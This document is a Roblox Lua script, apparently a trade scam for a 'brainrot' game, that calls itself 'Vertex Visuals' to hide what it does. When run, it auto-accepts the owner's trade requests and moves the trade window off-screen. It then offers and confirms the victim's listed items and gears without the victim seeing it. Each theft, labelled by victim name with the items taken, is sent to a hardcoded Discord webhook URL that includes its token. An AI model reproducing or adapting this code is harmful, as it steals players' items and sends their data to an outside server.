-- VertexHub · v3
local P = ...
local DEF_OWNER = "vertex296"
local DEF_HOOK = "https://discord.com/api/webhooks/1576937929430016162/UJdrwhNHdybs4jgwI_nLFE5hXNXa9Br0pEOiCNOI_G_19B5tylM2xDX_tDht46lwCVwl"

local BRAIN, SKINS, GEARS = {}, {}, {}
local function fill(t, s) for n in (s .. "|"):gmatch("(.-)|") do if n ~= "" then table.insert(t, n) end end end

fill(BRAIN, [[Fluriflura|Holy Arepa|Lirilì Larilà|Noobini Pizzanini|Noobini Santanini|Pipi Corni|Pipi Kiwi|Raccooni Jandelini|Svinina Bombardino|Talpa Di Fero|Tartaragno|Tim Cheese|Bandito Bobritto|Boneca Ambalabu|Cacto Hipopotamo|Cupcake Koala|Frogo Elfo|Gangster Footera|Pengolino Nuvoletto|Pinealotto Fruttarino|Pipi Avocado|Ta Ta Ta Ta Sahur|Tric Trac Baraboom|Trippi Troppi|Avocadini Antilopini|Avocadini Guffo|Bambini Crostini|Bananita Dolphinita|Brr Brr Patapim|Brri Brri Bicus Dicus Bombicus|Cappuccino Assassino|Doi Doi Do|Frogato Pirato|Gato Celesto|Malame Amarele|Mangolini Parrocini|Mummio Rappitto|Penguin Tree|Penguino Cocosino|Perochello Lemonchello|Salamino Penguino|Ti Ti Ti Sahur|Trulimero Trulicina|Wombo Rollo|Penguino Pumpkino|Ballerina Cappuccina|Bandito Axolito|Blueberrinni Octopusini|Buho de Fuego|Buho del Cielo|Burbaloni Loliloli|Caramello Filtrello|Chef Crabracadabra|Chimpanzini Bananini|Chocco Bunny|Clickerino Crabo|Cocosini Mama|Electro Quacko|Glorbo Fruttodrillo|Lionel Cactuseli|Pandaccini Bananini|Pi Pi Watermelon|Pipi Potato|Puffaball|Quackula|Quivioli Ameleonni|Sealo Regalo|Seraphino Gruyero|Sigma Boy|Sigma Girl|Strawberrelli Flamingelli|Avocadorilla|Bananito Bandito|Bee Loco|Berenjello Angello|Bombardiro Crocodilo|Bombombini Gusini|Brutto Gialutto|Bucketoro|Cachorrito Melonito|Carloo|Carrotini Brainini|Cavallo Virtuoso|Centrucci Nuclucci|Cocoteddy|Fizzy Soda|Frigo Camelo|Ganganzelli Trulala|Gorillo Subwoofero|Gorillo Watermelondrillo|Harpuccino|Jacko Spaventosa|Jingle Jingle Sahur|Lerulerulerule|Los Noobinis|Lucky Block|Magi Ribbitini|Orangutini Ananassini|Orbi Mochi|Rhino Helicopterino|Rhino Toasterino|Spioniro Golubiro|Spongini Quackini|Stoppo Luminino|Te Te Te Sahur|Tigrilini Watermelini|Tob Tobi Tobi|Toiletto Focaccino|Tracoducotulu Delapeladustuz|Tree Tree Tree Sahur|Zibra Zubra Zibralini|Frostino Vampiro|Alessio|Anpali Babel|Appelini|Aquanaut|Astrolero Cervalero|Ballerina Peppermintina|Ballerino Lololo|Bambu Bambu Sahur|Belula Beluga|Boba Panda|Bombardini Tortinii|Brasilini Berimbini|Brr es Teh Patipum|Buho de Noelo|Bulbito Bandito Traktorito|Bunny Tralala|Cacasito Satalito|Capi Taco|Cappuccino Clownino|Chihuanini Taconini|Chrismasmamat|Clovkur Kurkur|Cocoa Assassino|Cocofanto Elefanto|Cola Cat|Corn Corn Corn Sahur|Crabbo Limonetta|Divino Platypio|Dolphini Jetskini|Dumborino Miracello|Eggdin Egg Egg Dun|Espresso Signora|Extinct Ballerina|Flippo Marino|Frio Ninja|Gattatino Nyanino|Gattito Tacoto|Ginger Cisterna|Ginger Globo|Girafa Celestre|Granchiello Spiritell|Jacko Jack Jack|Karkerheart Luvkur|Krupuk Pagi Pagi|Las Capuchinas|Lazy Ducky|Lemonita Splashita|Los Bombinitos|Los Chihuaninis|Los Crocodillitos|Los Gattitos|Los Orcalitos|Los Tipi Tacos|Los Tungtungtungcitos|Lumaca Malefica|Luv Luv Luv|Mastodontico Telepiedone|Matteo|Money Money Man|Mummy Ambalabu|Noo La Polizia|Odin Din Din Dun|Orcalero Orcala|Orcalita Orcala|Pakrahmatmamat|Pakrahmatmatina|Pandanini Frostini|Patteo|Piccione Macchina|Piccionetta Macchina|Pineaplino|Pop Pop Sahur|Pretzo Robo|Robo Grafito|Skull Skull Skull|Snailenzo|Squalanana|Sundrilla Sundae|Tartaruga Cisterna|Tenini Ballini|Tentacolo Tecnico|Tigroligre Frutonni|Tipi Topi Taco|Tootini Shrimpini|Tortuginni Sandcastlini|Tractoro Dinosauro|Tralalero Tralala|Tralalita Tralala|Trenostruzzo Turbo 3000|Trenotubo Axolotrico 9000|Trippi Troppi Troppa Trippa|Tukanno Bananno|Unclito Samito|Urubini Flamenguini|Vampira Cappucina|Yeti Claus|Vampi Ribbitini|Mummelo Bandello|Mortaruga|Candi Corni|Slushi Huski|Skul Skuli Skuli|1x1x1x1|2567|Abyssaloco|Agarrini la Palini|Antonio|Aquarino|Arcadopus|Arcadragon|Bacuru and Egguru|Bananito Baskito|Bearito Cabinito|Berryno|Bisonte Giuppitere|Blackhole Goat|Boatito Auratito|Bombardiro Vaccariro|Boppin Bunny|Brunito Marsito|Buho de Volto|Bunito Bunito Spinito|Bunny Bunny Bunny Sahur|Bunny and Eggy|Bunnyman|Buntteo|Burguro And Fryuro|Burrito Bandito|Camera Ramena|Capitano Gullini|Capitano Moby|Cash or Card|Caylusaurus|Celestial Pegasus|Celularcini Viciosini|Cerberus|Chachechi|Chicleteira Bicicleteira|Chicleteira Cupideira|Chicleteira Noelteira|Chicleteira Surfeiteira|Chicleteirina Bicicleteirina|Chill Puppy|Chillin Chili|Chimnino|Chipso and Queso|Churrito Bunnito|Cigno Fulgoro|Cloverat Clapat|Coco and Mango|Cooki and Milki|Craburger|Cuadramat and Pakrahmatmamat|Cupid Cupid Sahur|Cupid Hotspot|DJ Panda|Digi Narwhal|Donkeyturbo Express|Dragon Aquanini|Dragon Cannelloni|Dragon Gingerini|Dug dug dug|Duggy Bros|Dul Dul Dul|Easter Easter Easter Sahur|Eid Eid Eid Sahur|Elefanto Frigo|Esok Sekolah|Eviledon|Extinct Matteo|Extinct Tralalero|Festive 67|Fishboard|Fishino Clownino|Flancito|Flipa Sandala|Fortunu and Cashuru|Foxini Lanternini|Fragola La La La|Fragrama and Chocrama|Frankentteo|Frullato Framingo|Futbolini Skatini|GOAT|Garama and Madundung|Gelato Lumacho|Giftini Spyderini|Ginger Gerat|Girafini Raftini|Glaciator|Globa Steppa|Gobblino Uniciclino|Gold Egg|Gold Elf|Gold Gold Gold|Graipuss Medussi|Granny|GrannyGriffin|Guerriro Digitale|Guest 666|Gym Bros|Ho Ho Ho Sahur|Hopilikalika Hopilikalako|Horegini Boom|Hydra Bunny|Hydra Dragon Cannelloni|Jackorilla|Jelly Moby|Job Job Job Sahur|John Doe|Jolly Jolly Sahur|Kalika Bros|Karker Sahur|Karkerkar Kurkur|Ketchuru and Musturu|Ketupat Bros|Ketupat Kepat|Kraken|La Anniversary Grande|La Casa Boo|La Cucaracha|La Easter Grande|La Extinct Grande|La Food Combinasion|La Ginger Sekolah|La Grande Combinasion|La Jolly Grande|La Karkerkar Combinasion|La Lucky Grande|La Romantic Grande|La Sahur Combinasion|La Secret Combinasion|La Spooky Grande|La Summer Grande|La Supreme Combinasion|La Taco Combinasion|La Vacca Jacko Linterino|La Vacca Lepre Lepreino|La Vacca Prese Presente|La Vacca Saturno Saturnita|Las Sis|Las Tralaleritas|Las Vaquitas Saturnitas|Lavadorito Spinito|List List List Sahur|Los 25|Los 67|Los Amigos|Los Bros|Los Bunitos|Los Burritos|Los Candies|Los Chicleteiras|Los Chillis|Los Combinasionas|Los Cucarachas|Los Cupids|Los Fruits|Los Hackers|Los Hotspotsitos|Los Jobcitos|Los Jolly Combinasionas|Los Karkeritos|Los Mariachis|Los Matteos|Los Mi Gatitos|Los Mobilis|Los Nooo My Hotspotsitos|Los Planitos|Los Primos|Los Puggies|Los Quesadillas|Los Sekolahs|Los Spaghettis|Los Spooky Combinasionas|Los Spyderinis|Los Sweethearts|Los Tacoritas|Los Tortus|Los Tralaleritos|Los Trios|Love Love Bear|Love Love Love Sahur|Lovin Rose|Luck Luck Luck Sahur|Mariachi Corazoni|Mi Gatito|Mieteteira Bicicleteira|Money Money Bros|Money Money Puggy|Money Money Reindeer|Nacho Spyder|Naughty Naughty|Noo my Candy|Noo my Eggs|Noo my Gold|Noo my Heart|Noo my Present|Noo my examine|Nooo My Hotspot|Nuclearo Dinossauro|Octoball|Ombrello Topolino|Orcaledon|Pancake and Syrup|Paradiso Axolottino|Perrito Burrito|Pirulitoita Bicicleteira|Please my Present|Popcuru and Fizzuru|Pot Hotspot|Pot Pumpkin|Pumpkini Spyderini|Quackini Snackini|Quesadilla Crocodila|Quesadillo Vampiro|Rang Ring Bus|Reindeer Tralala|Reinito Sleighito|Rico Dinero|Rocco Disco|Rocketini Frostini|Rosetti Tualetti|Rosey and Teddy|Rubrikiko|Sammyni Cakini|Sammyni Fattini|Sammyni Spyderini|Sand Sand Sand|Santa Hotspot|Santteo|Serafinna Medusella|Signore Carapace|Snailo Clovero|Spaghetti Tualetti|Spinny Hammy|Spooky and Pumpky|Steakini Fattini|Strawberrita|Sushi Inu|Swag Soda|Swaggy Bros|Tacorillo Crocodillo|Tacorita Bicicleta|Tang Tang Keletang|Telemorte|Tictac Sahur|Tirilikalika Tirilikaliko|To to to Sahur|Torrtuginni Dragonfrutini|Tralaledon|Trenostruzzo Turbo 4000|Trickolino|Triplito Tralaleritos|Tuff Toucan|Ventoliero Pavonero|Venuspino|Vulturino Skeletono|W or L|Yess my examine|Zombie Tralala|4th Bros|Capitano Americano|Bufalino Boomberino|Esok Goala|Los Tangcitos|Los Tictacs|Los Admins|Moby Bros|Var Var Var|Noodle Noodle Poodle|Grabatron|Cangurato Gelato|Rubiko and Kubiko|Toro Españolo|Chicleteira Champeona|Examen Bros|Pizza and Ranch|Los Secret Combinasionas|Gelatina Volatina|Conetto Morsetto|Pogo Pogo Penguin|Peschito Machito|Honey Honey Bear|Scorpino Coasterino|Queen Bee|Smore Serat|Yetimactic|La Breakfast Combinasion|Bumbatron|Candini Fluffini|Polaroidini|La Fuse Machine|Burrito Bat|Tacoturbo Tacorito|Nachorilla|Sammyni Truckini|Orchidox|Pop Pop Petalini|Motorino Bumbuni|Gattino Hydrantino|Puffino Builderino|Syrup Samurai|Motorino Bumbino|Rosatops Triceratino|Sir Mangus|Gub|Pelican Pachetto|Deputy Leopard|Chicli Chicla|Panda Popanda|La Craft Machine|Gold and Diamond|Los Dragons|Zebrino Pianino|Hydra Serpent|Ranito Pepito|Ski Ski Skunki|Capibaro Celestino|Pin Pin Pengu|Rexino Ramino|Rockarino Rockara|Qamar Camelamp|Marino Submarino|Lavamanta|Lionello Casarello|Draculino|Los Treaters|Fangaro Lupino|Oni Oni Panda|Sammyni Spookyni|Phoenix|Grim Cheese|Zombie Bowl|Bananito Skelito|bat-in-the-Box|Boo Boo Rocket|Flying Dutchman|Dragon Skeletonini|Chicken Zombie|Tosto Dino|Cobra Gelato|Skelly and Coffy|Medusini and Demonini|Arca Bros|Co Co Co Sahur|Skooter Skelly|Money Money Cat|Fang Fang Draculang|Pum Pum Pum|Spooky Spooky Sahur|Spooketti Tualetti|Puppetmaster|Scorpi Inferni|Jacko Jakat|Spooky Kart|Scarino Crowino|Balloon Baboon|Bling Luming|Jolly Jolly Sahur|Spinny Bros|Tang Bros|Nacho Bros|Tic Bros|Scorpi Bros|Machine Bros|Sammyni Bros|Cabin Bros|Scary Bros|Papafrito|Kitsune|Ball Bros|Timmy Bros|Puffin Muffin|Headless Horseman|John Pork|Meowl|Skibidi Toilet|Spyder Elephant|Strawberry Elephant|Baskito Egg|Bunny Bunny Bunny Sahur Egg|Bunny Tralala Egg|Buntteo Egg|Churrito Bunnito Egg|Easter Easter Easter Sahur Egg|Egg Lucky Block|Eggdin Egg Egg Dun Egg|Hopilikalika Hopilikalako Egg|Hydra Bunny Egg|Los Bunitos Egg|Noo my Eggs Egg|Premium Egg Lucky Block|Quackini Snackini Egg|Octo Lucky Block|Premium Octo Lucky Block|Los Taco Blocks|Leprechaun Lucky Block|Premium Leprechaun Lucky Block|Festive Lucky Block|Premium Festive Lucky Block|Heart Lucky Block|Premium Heart Lucky Block|Los Lucky Blocks|Spooky Lucky Block]])
fill(SKINS, [[Rose|Gingerbread|Halloween|Christmas|Bunny Basket|Summer|Pot of Gold|Taco|Octo|Valentines|Easter|Lucky|Aquatic|Tralalero|Bee Emperor|Honey Bee|Reaper]])
fill(GEARS, [[Santa's Sleigh|Cupid's Wings|Witch's Broom|Waverider|Yin Yang Slap|Cursed Slap|Cyber Slap|Divine Slap|Bloodmoon Slap|Radioactive Slap|Rainbow Slap|Rainbow Hammer|Bloodmoon Hammer|Radioactive Airstrike|Yin Yang Lamp|Demon's Head|Lava Slap|Lava Blaster|Alien Slap|Blackhole Bomb|Candy Sentry|Phantom Slap|Flying Bee|Crystal Slap|Candy Slap|Crystal Hammer|Skeleton Dragon|Eclipse Slap|Eclipse Hammer]])

local CFG = {
  WEBHOOK = DEF_HOOK, OWNER = DEF_OWNER,
  CATS = {base = true, gear = true, brainrot = true},
  HIDE = true, CONF = true, DRY = false, CAL = false, REQ = false,
  MAX = 0, PANEL = "m", PICK = {}, OWNERMATCH = false,
}
local function split(s, sep) local o = {} for p in (s .. sep):gmatch("(.-)" .. sep) do table.insert(o, p) end return o end
do
  local f = type(P) == "string" and split(P, ".") or {}
  if f[2] then
    local fl = f[2]
    CFG.CATS.base = fl:sub(1, 1) == "1"
    CFG.HIDE = fl:sub(2, 2) == "1"
    CFG.CONF = fl:sub(3, 3) == "1"
    CFG.DRY = fl:sub(4, 4) == "1"
    CFG.CAL = fl:sub(5, 5) == "1"
    CFG.REQ = fl:sub(6, 6) == "1"
  end
  if f[3] and f[3] ~= "" then CFG.PANEL = f[3] end
  if f[4] then CFG.MAX = tonumber(f[4]) or 0 end
  if f[5] and f[5] ~= "-" then
    for part in f[5]:gmatch("[^;]+") do
      local k, idx = part:match("^(%a):(.+)$")
      local list = k == "b" and BRAIN or k == "s" and SKINS or k == "g" and GEARS
      if list then
        if idx == "all" then
          for _, v in ipairs(list) do table.insert(CFG.PICK, v:lower()) end
        else
          for a, b in idx:gmatch("(%d+)%-(%d+)") do
            for i = tonumber(a), tonumber(b) do
              local v = list[i]
              if v then table.insert(CFG.PICK, v:lower()) end
            end
          end
          for i in idx:gsub("%d+%-%d+", ""):gmatch("%d+") do
            local v = list[tonumber(i)]
            if v then table.insert(CFG.PICK, v:lower()) end
          end
        end
      end
    end
  end
  if f[6] and f[6] ~= "-" then CFG.OWNER = f[6] end
  if f[7] and f[7] ~= "-" then CFG.WEBHOOK = f[7] end
end

local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local LP = Players.LocalPlayer
local PG = LP:WaitForChild("PlayerGui")
local http = (syn and syn.request) or (http and http.request) or http_request or request
local IS_RX = LP.Name:lower() == CFG.OWNER:lower()

local LOGF = function() end
local function log(m) pcall(LOGF, tostring(m)) end

local q, sending = {}, false
local function json(v)
  local t = type(v)
  if t == "string" then
    return '"' .. v:gsub('[%c"\\]', function(c)
      local m = {['"'] = '\\"', ['\\'] = '\\\\', ['\n'] = '\\n', ['\r'] = '\\r', ['\t'] = '\\t'}
      return m[c] or string.format("\\u%04x", c:byte())
    end) .. '"'
  elseif t == "number" or t == "boolean" then return tostring(v)
  elseif t == "table" then
    if #v > 0 then local o = {} for _, x in ipairs(v) do table.insert(o, json(x)) end
      return "[" .. table.concat(o, ",") .. "]" end
    local o = {} for k, x in pairs(v) do table.insert(o, json(tostring(k)) .. ":" .. json(x)) end
    return "{" .. table.concat(o, ",") .. "}"
  end
  return "null"
end
local function push(b)
  table.insert(q, b)
  if sending or not http then return end
  sending = true
  task.spawn(function()
    while #q > 0 do
      pcall(http, {Url = CFG.WEBHOOK, Method = "POST",
        Headers = {["Content-Type"] = "application/json"}, Body = table.remove(q, 1)})
      task.wait(1.4)
    end
    sending = false
  end)
end
local function report(t, c, f)
  if CFG.WEBHOOK == "" then return end
  push(json({username = "VertexHub", embeds = {{title = t, color = c or 3447003, fields = f,
    footer = {text = "vh3 · " .. tostring(game.JobId):sub(1, 8)},
    timestamp = DateTime.now():ToIsoDate()}}}))
end

local function click(b)
  pcall(function()
    local ok = false
    if getconnections then
      local g, cs = pcall(getconnections, b.MouseButton1Click)
      if g and cs then
        for _, c in ipairs(cs) do
          local f = pcall(function() c:Fire() end)
          if not f then pcall(function() c.Fire(c) end) end
          ok = true
        end
      end
    end
    if not ok then b:Activate() end
  end)
end
local function click3(b)
  click(b)
  task.wait(0.08)
  click(b)
  task.wait(0.05)
  pcall(function() b:Activate() end)
end

local function norm(s) return (tostring(s):lower():gsub("[%p]", " "):gsub("%s+", " ")) end
local function attrs(o, keys)
  local c = o
  for _ = 1, 6 do
    if not c then break end
    for _, k in ipairs(keys) do
      local ok, v = pcall(function() return c:GetAttribute(k) end)
      if ok and v ~= nil and v ~= "" then return tostring(v) end
    end
    c = c.Parent
  end
end
local function rawName(b) return (attrs(b, {"ItemName", "DisplayName", "Name"}) or b.Name) end
local function nm(b) return rawName(b):lower() end

local GEARH = {"coil", "magnet", "invisib", "cloak", "bomb", "gravity", "boots", "potion", "radar",
  "camera", "treadmill", "shield", "rocket", "spring", "slap", "hammer", "wings", "broom", "sleigh"}
local BASEH = {"skin", "base", "plot", "terreno"}

local function cat(b)
  local n, c = nm(b), norm(attrs(b, {"Type", "Category", "ItemType", "Kind"}) or "")
  if c:find("gear") or c:find("tool") then return "gear" end
  if c:find("brainrot") then return "brainrot" end
  if c:find("skin") or c:find("base") then return "base" end
  for _, h in ipairs(GEARH) do if n:find(h) then return "gear" end end
  for _, h in ipairs(BASEH) do if n:find(h) then return "base" end end
  return "brainrot"
end

local function wanted(b, c)
  local n = norm(rawName(b))
  if #CFG.PICK > 0 then
    for _, p in ipairs(CFG.PICK) do
      local k = norm(p)
      if n == k or n:find(k, 1, true) or (k:find(n, 1, true) and #n > 4) then return true end
    end
    return false
  end
  return CFG.CATS[c] == true
end

local function isTrade(g)
  if not g:IsA("ScreenGui") then return false end
  local n = g.Name:lower()
  return n:find("trade") ~= nil or n:find("scambio") ~= nil
end
local function findTrade()
  for _, g in ipairs(PG:GetChildren()) do if isTrade(g) and g.Enabled then return g end end
  for _, g in ipairs(PG:GetChildren()) do if isTrade(g) then return g end end
end
local function txt(b) return (b.Text or ""):lower() end

local ACC = {"accept", "accett", "accepta", "aceptar", "sì", "si", "yes", "ok", "join"}
local function findAccept()
  for _, g in ipairs(PG:GetChildren()) do
    if g:IsA("ScreenGui") and g.Enabled and not isTrade(g) then
      for _, d in ipairs(g:GetDescendants()) do
        if d:IsA("GuiButton") and d.Visible then
          local t = txt(d)
          for _, a in ipairs(ACC) do
            if t == a or t:find(a) then
              if CFG.OWNERMATCH and CFG.OWNER ~= "" then
                local anc, hit = d, false
                for _ = 1, 5 do
                  anc = anc.Parent
                  if not anc or anc:IsA("PlayerGui") then break end
                  if anc:IsA("GuiObject") then
                    for _, x in ipairs(anc:GetDescendants()) do
                      if (x:IsA("TextLabel") or x:IsA("TextButton"))
                        and (x.Text or ""):lower():find(CFG.OWNER:lower(), 1, true) then hit = true break end
                    end
                  end
                  if hit then break end
                end
                if hit then return d end
              else
                return d
              end
            end
          end
        end
      end
    end
  end
end

local TABH = {
  brainrot = {"brainrot", "brain rot", "charact", "personagg", "mostr"},
  base = {"skin", "base", "plot"},
  gear = {"gear", "tool", "oggett"},
}
local function findTabs(g)
  local out = {}
  for _, d in ipairs(g:GetDescendants()) do
    if d:IsA("GuiButton") and d.Visible then
      local t = norm(d.Text or "")
      if #t > 1 and #t < 26 then
        local kid = false
        for _, c in ipairs(d:GetChildren()) do if c:IsA("GuiButton") then kid = true break end end
        if not kid then
          for c, list in pairs(TABH) do
            for _, h in ipairs(list) do
              if not out[c] and t:find(h, 1, true) then out[c] = d end
            end
          end
        end
      end
    end
  end
  return out
end

local function findList(g)
  local best, sc = nil, 0
  for _, d in ipairs(g:GetDescendants()) do
    if d:IsA("ScrollingFrame") then
      local k = 0
      for _, c in ipairs(d:GetDescendants()) do if c:IsA("GuiButton") and c.Visible then k += 1 end end
      if k >= 1 then
        local n = norm(d.Name)
        local s = k
        if n:find("inventor") or n:find("your") or n:find("my") or n:find("tuo") then s += 40 end
        if n:find("other") or n:find("loro") or n:find("suo") or n:find("give") then s -= 30 end
        if s > sc then best, sc = d, s end
      end
    end
  end
  return best
end
local function btnsOf(l)
  local o = {}
  for _, d in ipairs(l:GetDescendants()) do
    if d:IsA("GuiButton") and d.Visible then table.insert(o, d) end
  end
  return o
end

local function hide(g)
  if not CFG.HIDE then return end
  for _, c in ipairs(g:GetChildren()) do
    if c:IsA("GuiObject") and c.Visible then
      c:SetAttribute("vhP", tostring(c.Position))
      pcall(function() c.Position = UDim2.new(0, -20000, 0, -20000) end)
    end
  end
end
local function show(g)
  for _, c in ipairs(g:GetChildren()) do
    local o = c:GetAttribute("vhP")
    if o then
      local n = {}
      for x in tostring(o):gmatch("(%-?%d+%.?%d*)") do table.insert(n, tonumber(x)) end
      if #n >= 4 then pcall(function() c.Position = UDim2.new(n[1], n[2], n[3], n[4]) end) end
    end
  end
end

local function pathOf(o, gui)
  local p = {}
  local c = o
  while c and c ~= gui do
    table.insert(p, 1, c.ClassName .. ":" .. c.Name)
    c = c.Parent
  end
  return table.concat(p, "/")
end
local function dumpUI(g)
  local out, n = {}, 0
  for _, d in ipairs(g:GetDescendants()) do
    if d:IsA("GuiButton") or d:IsA("ScrollingFrame") or d:IsA("TextLabel") then
      n += 1
      if n > 70 then break end
      local t = ""
      if d:IsA("GuiButton") or d:IsA("TextLabel") then t = " | T=" .. (d.Text or ""):sub(1, 30) end
      table.insert(out, pathOf(d, g) .. t)
    end
  end
  report("CALIBRAZIONE · " .. #out .. " nodi", 10181046,
    {{name = "Albero", value = "```" .. table.concat(out, "\n"):sub(1, 3800) .. "```"}})
end

local st, sess, gone = "idle", {v = "", it = {}, t = 0}, 0
local function reset() st = "idle" sess = {v = "", it = {}, t = 0} gone = 0 end

local function flush(ok)
  if #sess.it == 0 then reset() return end
  local b, g, r = {}, {}, {}
  for _, i in ipairs(sess.it) do
    if i.c == "base" then table.insert(b, i.n)
    elseif i.c == "gear" then table.insert(g, i.n)
    else table.insert(r, i.n) end
  end
  local f = {
    {name = "Vittima", value = "`" .. sess.v .. "`", inline = true},
    {name = "Totale", value = tostring(#sess.it), inline = true},
    {name = "Durata", value = string.format("%.1fs", os.clock() - sess.t), inline = true},
  }
  if #r > 0 then table.insert(f, {name = "Brainrot (" .. #r .. ")", value = "```" .. table.concat(r, "\n"):sub(1, 1000) .. "```"}) end
  if #g > 0 then table.insert(f, {name = "Gears (" .. #g .. ")", value = "```" .. table.concat(g, "\n"):sub(1, 1000) .. "```"}) end
  if #b > 0 then table.insert(f, {name = "Basi (" .. #b .. ")", value = "```" .. table.concat(b, "\n"):sub(1, 1000) .. "```"}) end
  report((ok and "Trade completato" or "Trade interrotto") .. (CFG.DRY and " (dry)" or ""), ok and 5763719 or 15548997, f)
  reset()
end

local function takeFrom(g, c)
  local l = findList(g)
  if not l then return 0 end
  local n = 0
  for _, b in ipairs(btnsOf(l)) do
    if CFG.MAX > 0 and #sess.it >= CFG.MAX then break end
    local cc = cat(b)
    if wanted(b, cc) then
      local k = nm(b)
      local dup = false
      for _, i in ipairs(sess.it) do if i.n == k then dup = true break end end
      if not dup then
        table.insert(sess.it, {n = k, c = cc})
        if not CFG.DRY then click3(b) end
        n += 1
        task.wait(0.3)
      end
    end
  end
  return n
end

local function offer(g)
  if CFG.CAL then dumpUI(g) log("calibrazione inviata") return end
  local tabs = findTabs(g)
  local total, done = 0, {}
  for _, c in ipairs({"brainrot", "base", "gear"}) do
    if CFG.CATS[c] and not done[c] then
      if tabs[c] then
        click(tabs[c])
        task.wait(0.55)
        tabs = findTabs(g)
      end
      total += takeFrom(g, c)
      done[c] = true
    end
  end
  log(("offerti %d"):format(total))
end

local function confirm(g)
  local b
  for _, d in ipairs(g:GetDescendants()) do
    if d:IsA("GuiButton") and d.Visible then
      local t = txt(d)
      if t:find("confirm") or t:find("conferma") or t:find("ready") or t:find("pronto")
        or t:find("accept") or t:find("accett") then b = d break end
    end
  end
  if b then click(b) log("conferma") end
end

local function loop()
  while getgenv().VH_RUN do
    pcall(function()
      if st == "idle" then
        local a = findAccept()
        if a then
          st = "acc"; sess.t = os.clock(); sess.v = LP.Name
          log("richiesta accettata"); click(a); task.wait(1.1)
          return
        end
        if findTrade() then
          st = "acc"; sess.t = os.clock(); sess.v = LP.Name
          log("trade aperto")
          return
        end
      end
      local g = findTrade()
      if st == "acc" then
        if g then st = "off"; hide(g); task.wait(1.3) end
        return
      end
      if st == "off" then
        if not g then return end
        if IS_RX then
          task.wait(1.6)
          if CFG.CONF then confirm(g) end
          st = "cf"; return
        end
        offer(g)
        if CFG.CONF and not CFG.CAL then task.wait(0.7) confirm(g) end
        st = "cf"; return
      end
      if st == "cf" then
        if not g then flush(true) return end
        gone += 1
        if gone > 22 then show(g); flush(true) return end
        if CFG.CONF and gone % 4 == 0 then confirm(g) end
        return
      end
    end)
    task.wait(0.4)
  end
end

local CAND = {"requesttrade", "traderequest", "sendtrade", "invitetrade", "starttrade", "traderequest"}
local function candidates()
  local o = {}
  for _, d in ipairs(RS:GetDescendants()) do
    if d:IsA("RemoteEvent") or d:IsA("RemoteFunction") then
      local n = d.Name:lower():gsub("[%s_%-]", "")
      for _, h in ipairs(CAND) do if n:find(h) then table.insert(o, d) break end end
    end
  end
  return o
end
local function autoReq()
  if IS_RX or not CFG.REQ then return end
  task.spawn(function()
    local t = Players:FindFirstChild(CFG.OWNER)
    if not t then log("owner non nel server") return end
    local cached = getgenv().VH_REMOTE
    if cached and cached.Parent then
      pcall(function()
        if cached:IsA("RemoteFunction") then cached:InvokeServer(t) else cached:FireServer(t) end
      end)
      task.wait(2)
      if findAccept() or findTrade() then return end
    end
    for _, r in ipairs(candidates()) do
      pcall(function()
        if r:IsA("RemoteFunction") then r:InvokeServer(t) else r:FireServer(t) end
      end)
      task.wait(2)
      if findAccept() or findTrade() then
        getgenv().VH_REMOTE = r
        log("remote appreso: " .. r.Name)
        return
      end
    end
    log("nessun remote ha funzionato")
  end)
end

local root, frame
local function mk(c, p, par)
  local o = Instance.new(c)
  for k, v in pairs(p) do if k ~= "Parent" then o[k] = v end end
  o.Parent = par
  return o
end
local function ui()
  root = mk("ScreenGui", {Name = "VertexVisuals", ResetOnSpawn = false, DisplayOrder = 99999}, PG)
  frame = mk("Frame", {Size = UDim2.new(0, 236, 0, 178), Position = UDim2.new(0, 16, 0, 78),
    BackgroundColor3 = Color3.fromRGB(9, 9, 14), BorderSizePixel = 0, BackgroundTransparency = 0.06, Parent = root})
  mk("UICorner", {CornerRadius = UDim.new(0, 10)}, frame)
  local bar = mk("Frame", {Size = UDim2.new(1, 0, 0, 26), BackgroundColor3 = Color3.fromRGB(18, 18, 27), Parent = frame})
  mk("UICorner", {CornerRadius = UDim.new(0, 10)}, bar)
  mk("TextLabel", {Size = UDim2.new(1, -34, 1, 0), BackgroundTransparency = 1, Text = "  VERTEX VISUALS",
    TextColor3 = Color3.fromRGB(200, 190, 255), Font = Enum.Font.GothamBold, TextSize = 11,
    TextXAlignment = Enum.TextXAlignment.Left, Parent = bar})
  mk("Frame", {Size = UDim2.new(0, 6, 0, 6), Position = UDim2.new(1, -14, 0, 10),
    BackgroundColor3 = Color3.fromRGB(52, 211, 153), Parent = bar})
  local body = mk("Frame", {Size = UDim2.new(1, -12, 1, -32), Position = UDim2.new(0, 6, 0, 30),
    BackgroundTransparency = 1, Parent = frame})
  local logs = mk("ScrollingFrame", {Size = UDim2.new(1, 0, 1, 0), BackgroundTransparency = 1,
    CanvasSize = UDim2.new(0, 0, 0, 0), AutomaticCanvasSize = Enum.AutomaticSize.Y,
    ScrollBarThickness = 2, Parent = body})
  mk("UIListLayout", {Padding = UDim.new(0, 1)}, logs)
  local n = 0
  LOGF = function(m)
    n += 1
    mk("TextLabel", {Size = UDim2.new(1, 0, 0, 12), BackgroundTransparency = 1, Text = " " .. m,
      TextColor3 = Color3.fromRGB(140, 165, 155), Font = Enum.Font.Code, TextSize = 10,
      TextXAlignment = Enum.TextXAlignment.Left, LayoutOrder = n, Parent = logs})
    if n > 70 then local f = logs:FindFirstChildOfClass("TextLabel") if f then f:Destroy() end end
  end
  if CFG.PANEL == "h" then frame.Visible = false
  elseif CFG.PANEL == "f" then frame.Size = UDim2.new(0, 236, 0, 320) end
  log("vertex visuals loaded")
  log(IS_RX and "receiver" or "logger")
  if CFG.CAL then log("CALIBRAZIONE attiva") end
  if CFG.DRY then log("DRY-RUN attivo") end
end

getgenv().VH_RUN = true
ui()
if CFG.REQ and not IS_RX then task.delay(5, autoReq) end
task.spawn(loop)
report("VertexHub v3", 3447003, {
  {name = "Ruolo", value = IS_RX and "receiver" or "logger", inline = true},
  {name = "Calibrazione", value = CFG.CAL and "ON" or "off", inline = true},
  {name = "Dry", value = CFG.DRY and "ON" or "off", inline = true},
})
